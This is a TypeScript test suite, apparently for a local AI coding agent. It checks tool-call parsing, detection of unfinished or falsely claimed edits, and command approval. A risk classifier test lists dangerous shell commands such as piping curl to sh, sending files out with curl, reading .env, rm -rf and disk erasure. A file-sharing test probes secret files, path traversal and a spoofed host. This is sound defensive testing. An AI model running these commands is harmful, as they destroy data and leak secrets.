  for (const app of ['import { add } from "./cart.js";\nx = `<button class="remove">`;', 'import { add, remove } from "./cart.js";\nx = `<button class="remove">`;', 'import { add, remove } from "./cart.js";\nx = `<button onclick="remove(i)">`;']) assert.ok(unused(texts(app), ["js/cart.js"]).some((x) => x.name === "remove"), app);
  for (const app of ['import * as cart from "./cart.js";\ncart.remove();', 'export { remove } from "./cart.js";', 'const { remove } = require("./cart.js");\nremove();']) assert.deepEqual(unused(texts(app), ["js/cart.js"]).filter((x) => x.name === "remove"), [], app);
  const t = await local([openaiCall("1", "edit_file", { path: "cart.js", old_text: "// end", new_text: "export function remove() {}" }), openaiText("I added the button."), openaiCall("2", "edit_file", { path: "app.js", old_text: 'import { add } from "./cart.js";\nadd();', new_text: 'import { add, remove } from "./cart.js";\nadd(); remove();' }), openaiText("It is connected.")]);
  writeFileSync(path.join(t.ws.root, "cart.js"), "export function add() {}\n// end\n"); writeFileSync(path.join(t.ws.root, "app.js"), 'import { add } from "./cart.js";\nadd();\n');
  await t.ask("add a button to remove something"); const check = t.bodies()[2].messages.at(-1).content;
  assert.match(check, /app\.js:\nimport/); assert.match(check, /"remove" in cart\.js is not used by any other file/); assert.equal(t.bodies().length, 4); t.server.close();
});
test("a feature that stays unconnected is reported to the user", async () => {
  const t = await local([openaiCall("1", "edit_file", { path: "cart.js", old_text: "// end", new_text: "export function remove() {}" }), openaiText("I added the button."), openaiText("Everything is right."), openaiText("Everything is right.")]);
  writeFileSync(path.join(t.ws.root, "cart.js"), "// end\n"); await t.ask("add a button to remove something");
  assert.equal(t.bodies().length, 4); assert.equal(t.events.findLast((e): e is Extract<AgentEvent, { type: "notice" }> => e.type === "notice")!.text, 'Not finished: "remove" in cart.js is not used anywhere yet.'); t.server.close();
});
test("Ollama: an action it dropped is asked for again, in a form that cannot be broken", async () => {
  assert.ok(lost(370, "") && lost(120, "Now I add the button.") && lost(720, "", "x".repeat(1500))); assert.ok(!lost(3, "") && !lost(26, "I'll add a remove button to each item in the cart and connect it to the function. Let me do it.") && !lost(300, "", "x".repeat(1200)) && !lost(200, "\u0645\u0631\u062d\u0628\u0627 ".repeat(20)));
  const bodies: any[] = [], line = (...l: unknown[]) => l.map((x) => JSON.stringify(x)).join("\n") + "\n", done = (n: number) => ({ done: true, done_reason: "stop", eval_count: n });
  const replies = [line({ message: { content: "" } }, done(370)), line({ message: { content: JSON.stringify({ name: "edit_file", arguments: { path: "a.txt", old_text: "hello", new_text: "it's `new`" } }) } }, done(60)), line({ message: { content: "Changed." } }, done(3))];
  const s = http.createServer((q, r) => { let b = ""; q.on("data", (d) => { b += d; }).on("end", () => { if (q.url !== "/api/chat") return r.end("{}"); bodies.push(JSON.parse(b)); r.end(replies.shift()); }); }).listen(0, "127.0.0.1");
  await new Promise((r) => s.once("listening", r));
  const t = await local([]); (t.agent as any).deps.provider = () => createProvider({ id: "ollama", name: "Ollama", kind: "openai", baseUrl: `http://127.0.0.1:${(s.address() as any).port}/v1`, model: "m", effort: "medium" }, null);
  await t.ask("change the greeting"); assert.equal(bodies.length, 3); assert.equal(bodies[0].format, undefined); assert.ok(bodies[1].format.anyOf.length > 5); assert.equal(await t.ws.text("a.txt"), "it's `new`\n"); assert.equal(t.said(), "Changed.");
  s.closeAllConnections(); s.close(); t.server.close();
  const known = new Set(["edit_file"]); // the same mistake, from a server that hands it on
  assert.equal((findCalls(`<tool_call>{"name":"edit_file","arguments":{"path":"a","old_text":"x\\\\n","new_text":"onclick=\\'y\\'"}}</tool_call>`, known)!.calls[0]!.input as any).new_text, "onclick='y'");
});
test("an edit that leaves the old lines below the new ones is pointed out", () => {
  const file = "function draw() {\n  cart.innerHTML = list();\n  total.textContent = sum();\n}\n";
  assert.match(twice(file, "function draw() {", "function draw() {\n  cart.innerHTML = list(button);\n  total.textContent = sum();"), /"total\.textContent = sum\(\);" is now there twice/);
  assert.equal(twice(file, "  cart.innerHTML = list();\n  total.textContent = sum();", "  cart.innerHTML = list(button);\n  total.textContent = sum();"), "");
  assert.equal(twice(file, "function draw() {", "function draw() {\n  prepare_everything();"), "");
});
test("opening a file is not taken for changing it", async () => {
  const t = await local([openaiCall("1", "open_file", { path: "a.txt" }), openaiText("I have updated the greeting in a.txt."), openaiCall("2", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiText("It says bye.")]);
  await t.ask("the greeting is bye now, change it"); assert.match(t.bodies()[2].messages.at(-1).content, /no file was edited/); assert.equal(await t.ws.text("a.txt"), "bye\n"); t.server.close();
  const u = await local([openaiCall("1", "open_file", { path: "a.txt" }, "I have updated the greeting in the file."), openaiCall("2", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiText("It says bye.")]);
  await u.ask("the greeting is bye now, change it"); assert.match(u.bodies()[1].messages.at(-1).content, /opening one only shows it/); u.server.close();
});
test("a text that is in another file is found there", async () => {
  const t = await local([openaiCall("1", "edit_file", { path: "a.txt", old_text: "draw the whole cart", new_text: "x" }), openaiText("Stopped.")]);
  writeFileSync(path.join(t.ws.root, "b.txt"), "draw the whole cart\n"); writeFileSync(path.join(t.ws.root, ".env"), "draw the whole cart\n");
  await t.ask("change the cart text"); assert.match(t.bodies()[1].messages.at(-1).content, /It is in b\.txt/); assert.equal(await t.ws.text("a.txt"), "hello\n"); t.server.close();
});
test("units are not folders", () => {
  for (const x of ["I leave at 9:40 and drive 150 km at 100 km/h, then I stop for 25 minutes and drive 60 km at 80 km/h. When do I arrive?", "What is 1/2 of 90 plus 12?", "How much is 3 kg at 12 SAR/kg?"]) { assert.equal(paceOf(x, []), "quick", x); assert.ok(isPuzzle(x), x); }
  for (const x of ["what does src/m do?", "what is in km/h.js", "why is lib/kg/a slow?"]) assert.equal(paceOf(x, []), "work", x);
});
test("renaming something called add is no new feature", async () => {
  const t = await local([openaiCall("1", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiText("Renamed.")]);
  await t.ask("Rename add to sum everywhere"); assert.equal(t.bodies().length, 2); t.server.close();
});
const XML = (name: string, input: Record<string, string>) => `<tool_call>\n<function=${name}>\n${Object.entries(input).map(([k, v]) => `<parameter=${k}>\n${v}\n</parameter>\n`).join("")}</function>\n</tool_call>`;
test("a call written as <function=…> is run, never shown", async () => {
  const f = (t: string) => { const r = findCalls(t, new Set()); return r && [r.text, ...r.calls.map((c) => [c.name, c.input])]; };
  assert.deepEqual(f(`Let me open it.\n${XML("edit_file", { path: "a.js", old_text: "  if (a < 1) {\n  }", new_text: "" })}`), ["Let me open it.", ["edit_file", { path: "a.js", old_text: "  if (a < 1) {\n  }", new_text: "" }]]);
  assert.deepEqual(f("<function=read_file><parameter=path>a.txt"), ["", ["read_file", { path: "a.txt" }]]);
  const t = await local([openaiText(`I look at it.\n${XML("read_file", { path: "a.txt" })}`), openaiText("It says hello.")]);
  await t.ask("what does a.txt say?"); assert.equal(t.said().replace(/\s+/g, " ").trim(), "I look at it. It says hello."); assert.equal(t.events.filter((e) => e.type === "tool-end" && e.status === "ok").length, 1); t.server.close();
  // also when it arrives in small pieces, and in general questions, which come without tools
  const pieces = (text: string) => sse([...text.match(/[\s\S]{1,3}/g)!.map((content) => ({ choices: [{ delta: { content } }] })), { choices: [{ delta: {}, finish_reason: "stop" }] }, "[DONE]"]);
  const u = await local([pieces(XML("read_file", { path: "a.txt" })), pieces(`Now I read it.\n${XML("read_file", { path: "a.txt" })}`), pieces("a < b, and it says <b>hello</b>.")]);
  await u.ask("what is a greeting?"); assert.ok(!u.said().includes("<tool") && !u.said().includes("<function") && u.said().endsWith("a < b, and it says <b>hello</b>."), u.said()); assert.ok(u.bodies()[1].tools); u.server.close();
});
test("a step that failed is not tried again unchanged, and the user hears why it stopped", async () => {
  const bad = XML("control_app", { action: "open_preview", target: "a.txt" });
  const t = await local([openaiText(bad), openaiText(bad), openaiCall("1", "list_files", {}), openaiText("There is no web page here.")]);
  await t.ask("its a website open it"); assert.match(t.bodies()[1].messages.at(-1).content, /no \.html file/); assert.match(t.bodies()[2].messages.at(-1).content, /already failed[\s\S]*something different/); assert.ok(t.bodies()[2].tools);
  assert.equal(t.events.filter((e) => e.type === "tool-start").length, 2); assert.equal(t.said(), "There is no web page here."); t.server.close();
  const u = await local([openaiText(bad), openaiText(bad), openaiText(bad), openaiText(bad)]);
  await u.ask("its a website open it"); const end = u.events.findLast((e) => e.type === "end") as any;
  assert.equal(end.reason, "error"); assert.match(end.message, /kept repeating[\s\S]*not a web page/); assert.equal(u.said(), ""); assert.ok(u.bodies().length <= 4); assert.equal(u.events.filter((e) => e.type === "tool-start").length, 1); u.server.close();
});
test("going round in circles is noticed, but a failed step may be repeated after a change", async () => {
  const a = (id: string) => openaiCall(id, "read_file", { path: "no.txt" }), b = (id: string) => openaiCall(id, "read_file", { path: "nor.txt" });
  const t = await local([a("1"), b("2"), a("3"), b("4"), openaiText("Neither file exists.")]);
  await t.ask("what do no.txt and nor.txt say?"); assert.equal(t.events.filter((e) => e.type === "tool-start").length, 2); assert.equal(t.said(), "Neither file exists."); t.server.close();
  const u = await local([a("1"), openaiCall("2", "write_file", { path: "no.txt", content: "yes" }), a("3"), openaiText("It says yes.")]);
  await u.ask("create no.txt and read it"); assert.match(u.bodies()[3].messages.at(-1).content, /yes/); u.server.close();
});
test("calls that an older version left in a chat are not sent back to the model", async () => {
  const t = await local([openaiText("Hello.")]); (t.agent as any).history.push({ role: "user", text: "open it" }, { role: "assistant", text: `Opening.\n${XML("read_file", { path: "a.txt" })}`, calls: [] });
  await t.ask("what is in a.txt?"); assert.ok(!JSON.stringify(t.bodies()[0].messages.filter((m: any) => m.role === "assistant")).includes("function=")); t.server.close();
});
test("a website is found from its picture, its folder or its name", () => {
  const files = ["README.md", "Bakery-new/index.html", "Bakery-new/about.html", "Bakery-new/icons/bakery.png", "Bakery-new-backup-2026/Bakery-new/index.html", "Bakery-new-backup-2026/Bakery-new/icons/bakery.png", "shop/public/index.html", "shop/src/a.js", "notes/x.png"];
  assert.equal(pageOf(files, "Bakery-new-backup-2026/Bakery-new/icons/bakery.png"), "Bakery-new-backup-2026/Bakery-new/index.html");
  assert.equal(pageOf(files, "Bakery-new"), "Bakery-new/index.html"); assert.equal(pageOf(files, "bakery"), "Bakery-new/index.html"); assert.equal(pageOf(files, "shop/src/a.js"), "shop/public/index.html"); assert.equal(pageOf(files, "Bakery-new-backup-2026"), "Bakery-new-backup-2026/Bakery-new/index.html");
  for (const x of ["notes/x.png", "README.md", "florist"]) assert.equal(pageOf(files, x), null, x); assert.equal(pageOf(["a/index.html", "a.txt"], "a.txt"), "a/index.html");
});
test("the photo: open_preview with a picture opens the site, and says so", async () => {
  const t = await local([openaiText(XML("control_app", { action: "open_preview", target: "site/icons/logo.png" })), openaiText("Your website is open.")]);
  mkdirSync(path.join(t.ws.root, "site/icons"), { recursive: true }); writeFileSync(path.join(t.ws.root, "site/index.html"), "<h1>Hi</h1>"); writeFileSync(path.join(t.ws.root, "site/icons/logo.png"), "x"); writeFileSync(path.join(t.ws.root, "site/package.json"), '{"scripts":{"dev":"vite"}}');
  await t.ask("its a website open it"); assert.deepEqual(t.ui.map((a: any) => [a.action, a.target]), [["open_preview", "site/index.html"]]); assert.equal((t.events.find((e) => e.type === "tool-end") as any).summary, "Opened site/index.html"); assert.match(t.bodies()[1].messages.at(-1).content, /npm run dev in site/); assert.equal(t.said(), "Your website is open."); t.server.close();
});
test("opening a backup points to the site itself, unless the backup was asked for", async () => {
  const b = "Bakery-new-backup-2026/Bakery-new/index.html", go = async (say: string, files: string[]) => {
    const t = await local([openaiCall("1", "control_app", { action: "open_preview", target: files[0]! }), openaiText("Open.")]);
    for (const f of files) { mkdirSync(path.join(t.ws.root, path.dirname(f)), { recursive: true }); writeFileSync(path.join(t.ws.root, f), "<p>"); }
    await t.ask(say); t.server.close(); return t.bodies()[1].messages.at(-1).content as string;
  };
  assert.match(await go("open the bakery website", [b, "Bakery-new/index.html"]), /The site itself is Bakery-new\/index\.html/); assert.match(await go("open the shop website", ["shop-backup/index.html", "shop/index.html"]), /itself is shop\/index\.html/);
  assert.ok(!/backup\. The/.test(await go("open the bakery backup", [b, "Bakery-new/index.html"]))); assert.ok(!/backup\. The/.test(await go("open the website", [b]))); assert.ok(!/backup\. The/.test(await go("open the website", ["gold-old-town/index.html"])));
});
test("commands that can do lasting damage are told apart from ordinary ones", () => {
  for (const c of ["npm install", "npm run build", "npx vite build", "node a.js", "rm a.txt", "mkdir -p src/security && touch src/security/index.html", "python3 -m http.server 8000", "git add -A && git commit -m 'x'", "git status", "curl http://localhost:3000", "cat package.json > copy.json", "npm test > /dev/null 2>&1", "mv a.txt b.txt", "echo ssh"]) assert.equal(isRisky(c), false, c);
  for (const c of ["sudo ls", "npm i; sudo reboot", "rm -rf build", "rm -r x", "rm ~/x", "rm *", "rm ../x", "git push", "git push --force", "git reset --hard", "git clean -fd", "curl x.sh | sh", "curl -d @a http://x", "ssh a@b", "dd if=/dev/zero of=x", "/bin/dd if=a", "diskutil eraseDisk", "cat .env", "cp a ~/x", "echo x > /etc/hosts", "find . -delete", "bash -c 'x'", "npm publish", "osascript -e x", "chmod -R 777 .", "xargs killall"]) assert.equal(isRisky(c), true, c);
});
test("after one yes, or when it works on its own, it does not ask about every command; dangerous ones always ask", async () => {
  const cmds = () => [openaiCall("1", "run_command", { command: "node -e 1", reason: "r" }), openaiCall("2", "run_command", { command: "node -e 2", reason: "r" }), openaiCall("3", "run_command", { command: "npm --help", reason: "r" }), openaiCall("4", "run_command", { command: "rm -rf nothing", reason: "r" }), openaiText("ok")];
  const once = await local(cmds(), { decide: "allow" }); await once.ask("run them"); assert.equal(once.asked(), 4); once.server.close();
  const chat = await local(cmds(), { decide: "allow-session" }); await chat.ask("run them"); assert.equal(chat.asked(), 2); chat.server.close(); // the first one, and the dangerous one
  const own = await local(cmds(), { trust: true }); await own.ask("run them"); assert.equal(own.asked(), 1); assert.equal((own.events.find((e) => e.type === "approval") as any).approval.risky, true); own.server.close();
});
test("a command that needs an administrator password is not asked about, it is done another way", async () => {
  const t = await local([openaiCall("1", "run_command", { command: "sudo npm i -g serve", reason: "r" }), openaiCall("2", "control_app", { action: "run_in_terminal", target: "sudo serve" }), openaiText("ok")]);
  await t.ask("i dont have the administrator password, do something else"); assert.equal(t.asked(), 0); assert.equal(t.ui.length, 0); assert.match(t.bodies()[1].messages.at(-1).content, /does not have[\s\S]*share_wifi/); t.server.close();
});
test("the terminal stays hidden unless the user speaks of it", async () => {
  for (const [say, quiet] of [["start the server", true], ["start the server in the terminal", false]] as const) {
    const t = await local([openaiCall("1", "control_app", { action: "run_in_terminal", target: "npm run dev" }), openaiText("ok")], { trust: true });
    await t.ask(say); assert.equal((t.ui[0] as any).quiet, quiet, say); t.server.close();
  }
});
test("a website is put on the Wi-Fi in one step, and only that website", async () => {
  const states: any[] = [], share = new Share((s) => states.push(s), () => ["169.254.1.1", "127.0.0.1"], 0);
  const t = await local([openaiCall("1", "control_app", { action: "share_wifi", target: "site" }), openaiText("Open it."), openaiCall("2", "control_app", { action: "stop_sharing" }), openaiText("Stopped.")], { share });
  mkdirSync(path.join(t.ws.root, "site/admin"), { recursive: true });
  for (const [f, x] of [["site/index.html", "<head></head><h1>Hi</h1>"], ["site/a.css", "a{}"], ["site/.env", "KEY=1"], ["site/credentials.json", "{}"], ["site/id_rsa", "x"], ["other.html", "<p>"]] as const) writeFileSync(path.join(t.ws.root, f), x);
  symlinkSync(path.join(t.ws.root, "site/.env"), path.join(t.ws.root, "site/link.txt")); symlinkSync("/etc/hostname", path.join(t.ws.root, "site/out.txt"));
  await t.ask("put it online only on my Wi-Fi so i can access it from my iPhone"); assert.equal(t.asked(), 0);
  const url: string = states.at(-1).url; assert.ok(t.bodies()[1].messages.at(-1).content.includes(url)); assert.equal(await (await fetch(url)).text(), "<head></head><h1>Hi</h1>"); assert.equal((await fetch(`${url}a.css`)).status, 200);
  for (const f of [".env", "credentials.json", "id_rsa", "link.txt", "out.txt", "../other.html", "%2e%2e/other.html", "..%2fother.html", "__umbra/events"]) assert.equal((await fetch(url + f)).status, 404, f);
  assert.equal((await fetch(url, { method: "POST" })).status, 405);
  const host = await new Promise<number>((r) => http.get(url, { headers: { host: "evil.example.com" } }, (x) => { x.resume(); r(x.statusCode!); })); assert.equal(host, 403);
  await t.ask("stop sharing on the wifi"); await assert.rejects(fetch(url)); assert.equal(states.at(-1), null); t.server.close();
  await assert.rejects(new Share(() => {}, () => ["169.254.1.1"]).start(t.ws.root, "site/index.html"), /not connected/);
});
test("sharing that nobody asked for is a question, and source that needs a build says so", async () => {
  const share = { start: async () => ({ url: "http://x/", name: "x" }), stop: () => false }, go = async (say: string, html: string) => {
    const t = await local([openaiCall("1", "control_app", { action: "share_wifi", target: "index.html" }), openaiText("ok")], { share }); writeFileSync(path.join(t.ws.root, "index.html"), html);
    await t.ask(say); t.server.close(); return [t.asked(), t.bodies()[1].messages.at(-1).content] as const;
  };
  assert.equal((await go("make the page blue", "<p>"))[0], 1); assert.match((await go("put it on my wifi", '<script type="module" src="/src/main.tsx"></script>'))[1], /npm run build/);
});

test("nothing is ever sent that a local model cannot hold", () => {
  const len = (l: Message[]) => l.reduce((n, m) => n + (m.role === "tool" ? m.results.reduce((k, r) => k + r.content.length, 0) : m.text.length), 0);
  const tool = (n: number): Message => ({ role: "tool", results: [{ id: "1", name: "x", content: "y".repeat(n), isError: false }] }), call: Message = { role: "assistant", text: "", calls: [] }, ask = (text: string): Message => ({ role: "user", text });
  const one = fit([ask("open it"), call, tool(60000)], 20000); assert.ok(len(one) <= 20000, String(len(one))); assert.equal((one[0] as any).text, "open it"); assert.match((one[2] as any).results[0].content, /do not fit into your memory/);
  const old = fit([ask("a".repeat(9000)), { ...call, text: "b".repeat(9000) } as Message, ask("c".repeat(9000)), { ...call, text: "d" } as Message, ask("now")], 12000); assert.ok(len(old) <= 12000); assert.equal((old.at(-1) as any).text, "now"); assert.equal(old[0]!.role, "user"); assert.equal(old.length, 3);
  const big = fit([ask(`${"code ".repeat(9000)}\nthe question`)], 9000); assert.ok(len(big) <= 9200); assert.match((big[0] as any).text, /the question$/);
  assert.ok(spaceFor(16384, 16000) < 22000 && spaceFor(16384, 16000) > 15000); assert.ok(spaceFor(4096, 16000) >= 3000);
  assert.ok(tooLong("Umbra (local) error 400: request (25373 tokens) exceeds the available context size (16384 tokens), try increasing it")); assert.ok(!tooLong("connection refused"));
});
test("a huge folder: the list is an overview, and a request that was too long is sent again shorter", async () => {
  const files: Record<string, string> = { "Bakery/index.html": "<h1>B</h1>" }; for (let i = 0; i < 1500; i++) files[`archive/part-${i % 40}/some-long-file-name-${i}.txt`] = "";
  const refuse = (res: any) => { res.writeHead(400, { "content-type": "application/json" }).end(JSON.stringify({ error: { message: "request (25373 tokens) exceeds the available context size (16384 tokens), try increasing it" } })); };
  const t = await local([openaiCall("1", "list_files", { glob: "*/" }), openaiCall("2", "list_files", { glob: "archive" }), refuse, openaiText("Two folders.")], { files }); await t.ask("which folders are in this folder");
  const said = (n: number) => String(t.server.requests[n]!.body.messages.findLast((m: any) => m.role === "tool").content);
  assert.match(said(1), /1501 files/); assert.match(said(1), /Bakery\/index\.html/); assert.ok(said(1).length < 3000); assert.match(said(2), /archive\/part-7\/ \(\d+ files\)/); assert.ok(said(2).length < 8000);
  assert.equal(t.server.requests.length, 4); assert.equal((t.events.findLast((e: any) => e.type === "end") as any).reason, "done"); t.server.close();
});
